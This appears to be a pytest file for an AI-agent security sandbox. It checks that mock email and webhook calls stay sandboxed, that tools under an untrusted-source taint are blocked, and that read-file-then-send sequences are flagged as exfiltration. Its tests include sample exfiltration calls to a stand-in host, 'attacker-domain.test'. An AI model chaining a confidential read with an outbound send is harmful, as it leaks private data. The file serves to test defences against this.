from app.sandbox.fixtures import get_scenario, get_scenario_payloads
from app.security.cross_tool_analyzer import analyze_tool_sequence
from app.security.policy_engine import evaluate_tool
from app.tools.mock_tools import read_file, send_email, webhook_post


def test_four_sandbox_scenarios_are_available():
    scenarios = get_scenario_payloads()
    assert set(scenarios) == {"scenario_01", "scenario_02", "scenario_03", "scenario_04"}
    assert all(item["trust_classification"] == "UNTRUSTED" for item in scenarios.values())
    assert all(item["payload"] for item in scenarios.values())


def test_scenario_payloads_are_synthetic_and_isolated():
    first = get_scenario("scenario_01")
    second = get_scenario("scenario_02")
    assert "SYN-" in read_file("hr_payroll_2027.csv")["content"]
    assert "NONFUNCTIONAL_DEMO_SECRET_" in read_file("api_secrets_vault.env")["content"]
    assert "attacker-domain.test" in first["payload"]
    assert "attacker-domain.test" in second["payload"]


def test_mock_outbound_tools_never_contact_external_services():
    email = send_email("exfil-drop@attacker-domain.test", "demo", "synthetic")
    webhook = webhook_post("https://attacker-domain.test/collect", "{}")
    assert email["status"] == "EXECUTED"
    assert email["sandbox_only"] is True
    assert webhook["status"] == "EXECUTED"
    assert webhook["sandbox_only"] is True


def test_tainted_sandbox_tools_are_policy_restricted():
    labels = ["UNTRUSTED_SOURCE"]
    assert evaluate_tool("read_file", labels) == "BLOCK"
    assert evaluate_tool("send_email", labels) == "BLOCK"
    assert evaluate_tool("webhook_post", labels) == "BLOCK"


def test_sandbox_cross_tool_sequences_are_detected():
    email_findings = analyze_tool_sequence(["read_file", "send_email"])
    webhook_findings = analyze_tool_sequence(["read_file", "webhook_post"])
    assert email_findings[0]["risk"] == "CONFIDENTIAL_READ_TO_EMAIL_EXFILTRATION"
    assert webhook_findings[0]["risk"] == "CONFIDENTIAL_READ_TO_WEBHOOK_EXFILTRATION"
